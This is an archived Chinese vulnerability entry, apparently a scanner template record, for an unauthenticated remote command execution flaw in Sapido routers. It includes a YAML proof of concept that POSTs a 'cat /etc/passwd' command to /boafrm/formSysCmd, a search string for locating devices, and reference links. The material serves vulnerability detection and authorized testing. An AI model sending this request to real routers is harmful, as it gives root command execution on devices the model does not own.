---
title: 'sapido-router-rce: Sapido 多款路由器 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sapido多款路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sapido-router-rce.yaml
biupoc_url: https://poc.biu.life/ti/DrHKXTjDfopo7LMGKCUFTJkn2w6QdeX1lV82STcnmdSKElhVj0wBd1d3HK2q_3bY8nT4iYDth6mLxc5dV3tQ5_Bh0_xQu6fj2FBubOy5cMOsg8cQsQdMkv1pLw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Sapido-%E5%A4%9A%E6%AC%BE%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/IOT%E5%AE%89%E5%85%A8/Sapido/Sapido%E5%A4%9A%E6%AC%BE%E8%B7%AF%E7%94%B1%E5%99%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%26%E7%AA%81%E7%A0%B4/
- https://stack.chaitin.com/poc/detail/519
- https://www.ddpoc.com/DVB-2021-2533.html
- https://blog.csdn.net/qq_65379983/article/details/146715880
- https://www.sentinelone.com/vulnerability-database/cve-2025-6559/
- https://github.com/smallpiggy/Sapido--rce
- https://cn-sec.com/archives/1877885.html
- https://blog.csdn.net/qq_36197704/article/details/115864338
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-51486
- https://www.cnblogs.com/hmesed/p/16249127.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-4242
- https://www.sentinelone.com/vulnerability-database/cve-2019-25487/
---

# sapido-router-rce: Sapido 多款路由器 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DrHKXTjDfopo7LMGKCUFTJkn2w6QdeX1lV82STcnmdSKElhVj0wBd1d3HK2q_3bY8nT4iYDth6mLxc5dV3tQ5_Bh0_xQu6fj2FBubOy5cMOsg8cQsQdMkv1pLw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sapido多款路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sapido多款路由器在未授权的情况下，导致任意访问者可以以Root权限执行命令http://xxx.xxx.xxx.xxx/syscmd.asphttp://xxx.xxx.xxx.xxx/syscmd.htmapp="Sapido-路由器"

## PoC

```yaml
id: sapido-router-rce

info:
  name: Sapido 多款路由器 远程命令执行漏洞
  author: zan8in
  severity: critical
  description: |
    Sapido多款路由器在未授权的情况下，导致任意访问者可以以Root权限执行命令
    http://xxx.xxx.xxx.xxx/syscmd.asp
    http://xxx.xxx.xxx.xxx/syscmd.htm
    app="Sapido-路由器"
  reference:
    - http://wiki.peiqi.tech/wiki/iot/Sapido/Sapido%20%E5%A4%9A%E6%AC%BE%E8%B7%AF%E7%94%B1%E5%99%A8%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /boafrm/formSysCmd
      body: |
        sysCmd=cat+%2Fetc%2Fpasswd&apply=Apply&submit-url=%2Fsyscmd.htm&msg=
    expression: response.status == 302 && response.body.bcontains(b'<H1>302 Redirect</H1>') && response.headers["location"].contains("/syscmd.htm")
expression: r0()
```

独立文件：[`pocs/2025/2025_sapido-router-rce-sapido-多款路由器-远程命令执行漏洞.yaml`](../../pocs/2025/2025_sapido-router-rce-sapido-多款路由器-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sapido-router-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/Sapido-%E5%A4%9A%E6%AC%BE%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/IOT%E5%AE%89%E5%85%A8/Sapido/Sapido%E5%A4%9A%E6%AC%BE%E8%B7%AF%E7%94%B1%E5%99%A8%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E%26%E7%AA%81%E7%A0%B4/
- https://stack.chaitin.com/poc/detail/519
- https://www.ddpoc.com/DVB-2021-2533.html
- https://blog.csdn.net/qq_65379983/article/details/146715880
- https://www.sentinelone.com/vulnerability-database/cve-2025-6559/
- https://github.com/smallpiggy/Sapido--rce
- https://cn-sec.com/archives/1877885.html
- https://blog.csdn.net/qq_36197704/article/details/115864338
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-51486
- https://www.cnblogs.com/hmesed/p/16249127.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-4242
- https://www.sentinelone.com/vulnerability-database/cve-2019-25487/
